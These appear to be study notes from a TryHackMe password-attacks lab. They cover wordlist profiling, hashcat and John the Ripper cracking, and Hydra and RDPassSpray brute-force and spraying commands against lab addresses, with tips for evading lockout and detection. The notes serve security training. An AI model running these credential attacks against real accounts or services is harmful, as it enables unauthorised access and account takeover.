# Password Cracking vs Guessing
## Password Cracking
- Used to find passwords from `encrypted` or `hashed data` to plaintext data  
- Attackers obtain said info from:
   1) Compromised computer  
   2) Utilizing password attacking techniques to crack the hashed passwords using various tools
- Password cracking
   - Traditional technique in pen testing
- Can be performed locally or on systems controlled by the attacker

## Password guessing
- Used to target online protocols and services
- Considered time-consuming and opens up opportunity to geenrate logs for the failed login attempts
   - When conducted on a web-based system requires a new request to be sent for each attempt  
       - Which can be easily detected and could cause an account to be locked out if the target system is properly configured

---

# Password Profiling #1
- Word-lists are nice
- But you can also generate your own username lists/passwords  

## Default passwords
- It's worth trying a couple of default passwords against the targeted services.
- Manufacturers set default passwords with products/equipment like
   - Switches
   - Firewalls  
   - Routers  
   - With these devices some customers don't change their default password
       - It's good practice to try out `admin:admin` or `admin:123456`
- If you know the target device, you can look up the default passwords and try them out
### Websites with default passwords for various products  
- https://cirt.net/passwords
- https://default-password.info/
- https://datarecovery.com/rd/default-passwords/

### Weak passwords  
- Pros collect/generate weak password lists over time and combine them into alrger ones  
- Resources on the matter  
   1) https://www.skullsecurity.org/wiki/Passwords
   2) https://github.com/danielmiessler/SecLists/tree/master/Passwords

## Customized Wordlists  
- Best way to increase changes of finding valid credentials  
- Tools like `Cewl`  
   - Can be used to to crawl a website and extract strings/keywords  
   - Powerful tool to generate a wordlist specific to a given compnay or target  
   - Example : `user@thm$ cewl -w list.txt -d 5 -m 5 http://thm.labs`
       - `-w`   : writes contents to file, named `lists.txt`
       - `-m 5` : gather string/words that are 5 characters long or more  
       - `-d 5` : depth level of web crawling/spidering (default 2)
       - `http://thm.labs` the URL that's used

## Username Wordlists
- Gathering employees' names in the enumeration stage is essential.  
- We can generate username lists from the target's website.  
- For the following example
   - We'll assume we have a {first name} {last name} (ex: John Smith) and a method of generating usernames :
   ```bash

   {first name}: john
   {last name}: smith
   {first name}{last name}:  johnsmith  
   {last name}{first name}:  smithjohn   
   first letter of the {first name}{last name}: jsmith  
   first letter of the {last name}{first name}: sjohn   
   first letter of the {first name}.{last name}: j.smith  
   first letter of the {first name}-{last name}: j-smith  
   and so on
   ```
- Thankfully, there is a tool username_generator that could help create a list with most of the possible combinations if we have a first name and last name.
```bash

user@thm$ python3 username_generator.py -h
usage: username_generator.py [-h] -w wordlist [-u]

Python script to generate user lists for bruteforcing!

optional arguments:
 -h, --help            show this help message and exit
 -w wordlist, --wordlist wordlist
                       Specify path to the wordlist
 -u, --uppercase       Also produce uppercase permutations. Disabled by default
```
- Creating a wordlist that has the full name `John Smith` to a text file  
```bash
user@thm$ echo "John Smith" > users.lst
user@thm$ python3 username_generator.py -w users.lst
usage: username_generator.py [-h] -w wordlist [-u]
john
smith
j.smith
j-smith
j_smith
j+smith
jsmith
smithjohn
```
---

# Password Profiling #2
## Keyspace technique  
- We specify a range of characters, numbers and symbols in our wordlists
- The tool `crunch` is a powerful tool we can use to create an offline wordlist
   - We can specify number of options to include, `min`, `max` and options that follow
   ```bash
   user@thm$ crunch -h
   crunch version 3.6

   Crunch can create a wordlist based on the criteria you specify.   
   The output from crunch can be sent to the screen, file, or to another program.

   Usage: crunch   [options]
   where min and max are numbers

   Please refer to the man page for instructions and examples on how to use crunch.
   ```
- This example creates a wordlist containing all possible combinations of 2 characters  
   - Including `0-4` and `a-d`
   - The `-O` argument is used to save the output text to `crunch.txt`
   ```bash
   user@thm$ crunch 2 2 01234abcd -o crunch.txt
   Crunch will now generate the following amount of data: 243 bytes
   0 MB
   0 GB
   0 TB
   0 PB
   Crunch will now generate the following number of lines: xx
   crunch: 100% completed generating output
   ```
   - Below is a snippet of the output  
   ```bash
   user@thm$ cat crunch.txt
   00
   01
   02
   03
   04
   0a
   0b
   0c
   0d
   10
   .
   .
   .
   cb
   cc
   cd
   d0
   d1
   d2
   d3
   d4
   da
   db
   dc
   dd
   ```
- Do note that crunch can generate a very large text file depending ont he word lenght and combination option you specify  
   - The following creates a list with 8 characters minimum and max length containing the numbers 0-9, a-f lowercase and A-F uppercase
   ```bash
   crunch 8 8 0123456789abcdefABCDEF -o crunch.txt the file generated is 459 GB and contains 54875873536 words.
   ```
- We can also specify a character set while using the `-t` option to combine words of our choice  
   - `@` for lower case alpha letters
   - `,` upper case alpha characters  
   - `%` numeric characters  
   - `^` special characters including spaces

### Example  
- If a part of a password is known to us and we know it starts with `pass` and is followed by two numbers
   - We can use `%` to match the numbers  
- Below we generate a wordlist that contains `pass` followed by two numbers  
```bash
user@thm$  crunch 6 6 -t pass%%
Crunch will now generate the following amount of data: 700 bytes
0 MB
0 GB
0 TB
0 PB
Crunch will now generate the following number of lines: 100
pass00
pass01
pass02
pass03
```

---

# CUPP - Common User Passwords Profiler  
- Is an automatic/interactive tool written in python fro creating custom word lists  
- If you know the target's bday, petname, compnay name or other info this could be a useful tool to generate passwords based on the known info
- There's also support for a `1337/leet mode`
   - Subs in letters like a,i,e,t,o,s,g,z, with numbers

---

# Dictionary Attack
- Technique used to guess passwords by using `well-known words or phrases`  
   - Relies on pre-gathered wordlists that were already generated/found
   - It's important to pick/create the best candidate wordlist for your target for this attack to be a succuess  
- `Hashcat` is commonly used to crack hashes

## Example  
- We have the following hash : `f806fc5a2a0d5ba2471600758452799c`  
   - Prior to the dictionary attack, gotta determine:
       1) What type of hash this is
       2) What wordlist to use or the attack mode to use

## To Identify The Hash  
- Could use, `hashid` or `hash-identifier`
```bash
         
user@machine$ hashcat -a 0 -m 0 f806fc5a2a0d5ba2471600758452799c /usr/share/wordlists/rockyou.txt
hashcat (v6.1.1) starting...
f806fc5a2a0d5ba2471600758452799c:rockyou

Session..........: hashcat
Status...........: Cracked
Hash.Name........: MD5
Hash.Target......: f806fc5a2a0d5ba2471600758452799c
Time.Started.....: Mon Oct 11 08:20:50 2021 (0 secs)
Time.Estimated...: Mon Oct 11 08:20:50 2021 (0 secs)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   114.1 kH/s (0.02ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests
Progress.........: 40/40 (100.00%)
Rejected.........: 0/40 (0.00%)
Restore.Point....: 0/40 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidates.#1....: 123456 -> 123123

Started: Mon Oct 11 08:20:49 2021
Stopped: Mon Oct 11 08:20:52 2021
```
- Breaking down the hashcat command used
   - `-a 0` : sets attack to dictionary attack
   - `-m 0` sets hash mode for cracking MD5 hashes  
       - Can use `hashcat -h` to check supported hashes  
   - `f806fc5a2a0d5ba2471600758452799c` : The hash to be cracked
       - Can also place hash in .txt file  
       - Or have multiple hashes  
   - `/usr/share/wordlists/rockyou.txt` : The wordlist
- The `-show` option shows the cracked value if the hash has been cracked  
```bash    
user@machine$ hashcat -a 0 -m 0 F806FC5A2A0D5BA2471600758452799C /usr/share/wordlists/rockyou.txt --show
f806fc5a2a0d5ba2471600758452799c:rockyou

# The cracked hash : rockyou
```

---

# Brute Force
- Biggest difference between a dictionary and brute-force attack
   - Dictionary attack uses wordlist that has all possible passwords  
   - Brute force attack tries `all combinations` of a character or characters
```bash
         
user@machine$ hashcat -a 3 ?d?d?d?d --stdout
1234
0234
2234
3234
9234
4234
5234
8234
7234
6234
..
..
```
   - `-a 3` : sets attack mode to brute force attack
   - `?d?d?d?d : the` ? `tells hashcat to use a digit, or in this case four digits that start from` 000 `->` 999   `-` --stdout` prints results to terminal
## Cracking : 05A5CF06982BA7892ED2A6D38FE832D6
```bash
         
user@machine$ hashcat -a 3 -m 0 05A5CF06982BA7892ED2A6D38FE832D6 ?d?d?d?d
05a5cf06982ba7892ed2a6d38fe832d6:2021

Session..........: hashcat
Status...........: Cracked
Hash.Name........: MD5
Hash.Target......: 05a5cf06982ba7892ed2a6d38fe832d6
Time.Started.....: Mon Oct 11 10:54:06 2021 (0 secs)
Time.Estimated...: Mon Oct 11 10:54:06 2021 (0 secs)
Guess.Mask.......: ?d?d?d?d [4]
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........: 16253.6 kH/s (0.10ms) @ Accel:1024 Loops:10 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests
Progress.........: 10000/10000 (100.00%)
Rejected.........: 0/10000 (0.00%)
Restore.Point....: 0/1000 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-10 Iteration:0-10
Candidates.#1....: 1234 -> 6764

Started: Mon Oct 11 10:54:05 2021
Stopped: Mon Oct 11 10:54:08 2021

```

# Rule-Based Attacks  
## Aka Hybrid attacks  
- Assumptions made about attacker knowing something about password policy
- Rules are applied to create passwords within the guidelines of the `password policy`
   - Which in theory should generate valid passwords
- Pre-existing wordlist can be useful when generating passwords that fit a policy

## For this attack
- We can expand our owrdlist using either `hashcat` or `john the ripper`
   - But for this particular example, we're sticking with `Jack`
- Typically `John the Ripper` has a config file that contains rule sets that can be located either in  
   - `/etc/john/john.conf`  
   - `/opt/john/john.conf`
- You can use `cat` to read the available rules
```bash
user@machine$ cat /etc/john/john.conf|grep "List.Rules:" | cut -d"." -f3 | cut -d":" -f2 | cut -d"]" -f1 | awk NF
JumboSingle
o1
o2
i1
i2
o1
i1
o2
i2
best64
d3ad0ne
dive
InsidePro
T0XlC
rockyou-30000
specific
ShiftToggle
Split
Single
Extra
OldOffice
Single-Extra
Wordlist
ShiftToggle
Multiword
best64
Jumbo
KoreLogic
T9
```
- There's a ton of rules that we can use
   - Running the following command will turn our one password into 76
   - To create a wordlist with only one password that has the string `tryhackme` with the `base64` rule, we do the following
   ```bash          
   user@machine$ john --wordlist=/tmp/single-password-list.txt --rules=best64 --stdout | wc -l
   Using default input encoding: UTF-8
   Press 'q' or Ctrl-C to abort, almost any other key for status
   76p 0:00:00:00 100.00% (2021-10-11 13:42) 1266p/s pordpo
   76
   ```

### Adding Korelogic rule
- KoreLogic uses various built-in/custom rules to generate complex password lists  
```bash
         
user@machine$ john --wordlist=single-password-list.txt --rules=KoreLogic --stdout |grep "Tryh@ckm3"
Using default input encoding: UTF-8
Press 'q' or Ctrl-C to abort, almost any other key for status
Tryh@ckm3
7089833p 0:00:00:02 100.00% (2021-10-11 13:56) 3016Kp/s tryhackme999999
```

## Custom Rules
- Example : Create wordlist from pre-existing dictionary with custom mods to original dictionary
   - The goal : Add special characters to the beginning of each word and add numbers 0-9 at the end  
   - So we'll get : `[symbols]word[0-9]`
- Add the following at the end of john.conf
```bash
user@machine$ sudo vi /etc/john/john.conf  
[List.Rules:THM-Password-Attacks]  
Az"[0-9]" ^[!@#$]       
```
- [List.Rules:THM-Password-Attacks]  specify the rule name THM-Password-Attacks.
- Az represents a single word from the original wordlist/dictionary using -p.
- "[0-9]" append a single digit (from 0 to 9) to the end of the word. For two digits, we can add "[0-9][0-9]"  and so on.  
- ^[!@#$] add a special character at the beginning of each word. ^ means the beginning of the line/word. Note, changing ^ to $ will append the special characters to the end of the line/word.

#### Now let's create a file containing a single word password to see how we can expand our wordlist using this rule.
```bash
user@machine$ echo "password" > /tmp/single.lst
We include the name of the rule we created in the John command using the --rules option. We also need to show the result in the terminal.  
We can do this by using --stdout as follows:
```
John Rules
```bash
user@machine$ john --wordlist=/tmp/single.lst --rules=THM-Password-Attacks --stdout  
Using default input encoding: UTF-8  
!password0  
@password0  
#password0  
$password0
```

---

# Online Password Attacks
- Online attacks target networked services that use a username/password scheme — HTTP, SSH, VNC, FTP, SNMP, POP3, etc.
- Unlike offline cracking, each guess means a live request to the service, so these attacks are slower and noisier (easy to log/detect, risk of account lockout)
- `Hydra` is the go-to tool for brute-forcing logins across many protocols
   - Each protocol module has its own options/syntax, so check `hydra -h` and the module's help (`hydra <module> -U`) before running an attack

## Hydra — common flags
- `-l` : single username (use `-L` for a username wordlist)
- `-p` : single password (use `-P` for a path to a password wordlist)
- Target is given as `protocol://ip` (e.g. `ftp://10.10.x.x`, `ssh://10.10.x.x`)
- Always worth trying default creds first before committing to a full brute-force

## FTP
```bash
user@machine$ hydra -l ftp -P passlist.txt ftp://10.10.x.x
```

## SMTP
- Same syntax pattern, just swap the protocol (and specify the port, 25, if a tool needs it explicitly)
```bash
user@machine$ hydra -l email@company.xyz -P /path/to/wordlist.txt smtp://10.10.x.x -v
```
- Output shows `[25][smtp] host: ... login: ... password: ...` once a valid credential pair is found

## SSH
- Very common target since SSH is often internet-facing
- Can brute both username and password lists at once with `-L`/`-P`
```bash
user@machine$ hydra -L users.lst -P /path/to/wordlist.txt ssh://10.10.x.x -v
```
- Worth noting: many SSH servers throttle concurrent auth attempts, so hydra may warn you to reduce `-t` (parallel tasks)

## HTTP login forms
- Need to know the request type first (GET vs POST) — check with browser dev tools or a proxy like Burp Suite
- Hydra module syntax: `<url>:<form parameters>:<condition string>[:<optional>...]`
```bash
user@machine$ hydra -l admin -P 500-worst-passwords.txt 10.10.x.x http-get-form "/login-get/index.php:username=^USER^&password=^PASS^:S=logout.php" -f
```
- `^USER^` / `^PASS^` mark where hydra injects candidates from the wordlist(s)
- `F=` defines a **failure** condition (text seen on a failed login, e.g. "Invalid password")
- `S=` defines a **success** condition (text only seen after a valid login, e.g. a string unique to the post-login page like `logout.php`)
- Getting `F=`/`S=` right matters — it's how hydra tells a real hit apart from a false positive
- `-f` stops the attack as soon as one valid credential pair is found

## Other tools worth knowing
- Medusa
- Ncrack
- (and others — worth comparing syntax/feature sets across tools)

---

# Password Spraying
- Flips the brute-force logic around: instead of many passwords against **one** username, try **one** common weak password against **many** usernames
- Helps dodge account lockout policies, since each individual account only sees one failed attempt (not a flood)
- Works against SSH, SMB, RDP, SMTP, Outlook Web Access (OWA), and other auth systems
- Requires a valid username/email list up front — enumeration matters as much as the password guess itself

## Common weak-password patterns to try
- Season + year → `Fall2020`, `Spring2021`
- Month + year → `November2020`, `March2021`
- Company name + numbers → `TryHackMe01`, `TryHackMe02`
- Same patterns with a symbol added to satisfy complexity policies → `October2021!`, `Spring2021@`

## SSH
- Assumes a username list has already been built from enumeration
```bash
user@THM:~# cat usernames-list.txt
admin
victim
dummy
adm
sammy
```
- Spray the one password across all usernames with hydra:
```bash
user@THM:~$ hydra -L usernames-list.txt -p Spring2021 ssh://10.1.1.10
[INFO] Successful, password authentication is supported by ssh://10.1.1.10:22
[22][ssh] host: 10.1.1.10 login: victim password: Spring2021
[STATUS] attack finished for 10.1.1.10 (waiting for children to complete tests)
1 of 1 target successfully completed, 1 valid password found
```
- `-L` : loads the username wordlist
- `-p` : the single password sprayed against every username in the list

## RDP
- For an RDP service (e.g. found on a non-standard port like 3026), a dedicated tool like `RDPassSpray` fits better than hydra
- Install from its GitHub repo, then check usage:
```bash
user@THM:~# python3 RDPassSpray.py -h
```
- Key flags:
   - `-u` / `-U` : single username / username list
   - `-p` / `-P` : single password / password list
   - `-t` / `-T` : single target / target list
   - `-d` : domain name (useful in an Active Directory environment)
   - `-s` / `-r` : throttle/randomize delay between attempts (helps avoid detection/lockout)
   - `-n` : source hostnames list
   - `-o` : log results to CSV
   - `-V` : verbose, shows failed attempts too
- Single user/password example:
```bash
user@THM:~# python3 RDPassSpray.py -u victim -p Spring2021! -t 10.100.10.240:3026
[13-02-2021 16:47] - [+] Cred successful (maybe even Admin access!): victim :: Spring2021!
```
- Full spray against a username list, multiple RDP targets, and a domain:
```bash
user@THM:~# python3 RDPassSpray.py -U usernames-list.txt -p Spring2021! -d THM-labs -T RDP_servers.txt
```

## Other services and their common spraying tools
- **Outlook Web Access (OWA)**: SprayingToolkit (`atomizer.py`), MailSniper
- **SMB**: Metasploit — `auxiliary/scanner/smb/smb_login`
